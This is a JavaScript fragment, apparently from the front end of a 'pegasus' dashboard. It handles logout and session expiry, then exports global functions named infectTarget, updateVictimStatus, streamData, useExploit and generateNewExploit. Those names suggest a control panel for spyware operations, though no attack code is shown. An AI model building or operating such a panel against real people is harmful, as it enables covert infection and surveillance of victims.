        logoutBtn.className = 'btn btn-secondary btn-small';
        logoutBtn.title = 'Logout';
        logoutBtn.onclick = logout;
        
        userInfo.appendChild(logoutBtn);
    }
}

function logout() {
    if (confirm('Are you sure you want to logout?')) {
        clearSession();
        showNotification('Logged out successfully', 'info');
        setTimeout(() => {
            window.location.href = 'login.html';
        }, 1000);
    }
}

function clearSession() {
    localStorage.removeItem('pegasus_token');
    localStorage.removeItem('pegasus_session_expiry');
    localStorage.removeItem('pegasus_remember_me');
    
    // Clear session cookie
    document.cookie = 'pegasus_session=; expires=Thu, 01 Jan 1970 00:00:00 UTC; path=/;';
}

function extendSession() {
    const rememberMe = localStorage.getItem('pegasus_remember_me') === 'true';
    const sessionDuration = rememberMe ? 30 * 24 * 60 * 60 * 1000 : 24 * 60 * 60 * 1000;
    const expiry = new Date().getTime() + sessionDuration;
    
    localStorage.setItem('pegasus_session_expiry', expiry.toString());
    showNotification('Session extended successfully', 'success');
}

// Export functions for global access
window.infectTarget = infectTarget;
window.streamData = streamData;
window.updateVictimStatus = updateVictimStatus;
window.viewStream = viewStream;
window.downloadStream = downloadStream;
window.useExploit = useExploit;
window.viewExploit = viewExploit;
window.refreshData = refreshData;
window.cleanupOldData = cleanupOldData;
window.backupDatabase = backupDatabase;
window.generateNewExploit = generateNewExploit;
window.restartServer = restartServer;
window.exportReport = exportReport;
window.clearInfectForm = clearInfectForm;
window.closeModal = closeModal;
window.switchSection = switchSection;
window.logout = logout;
window.extendSession = extendSession;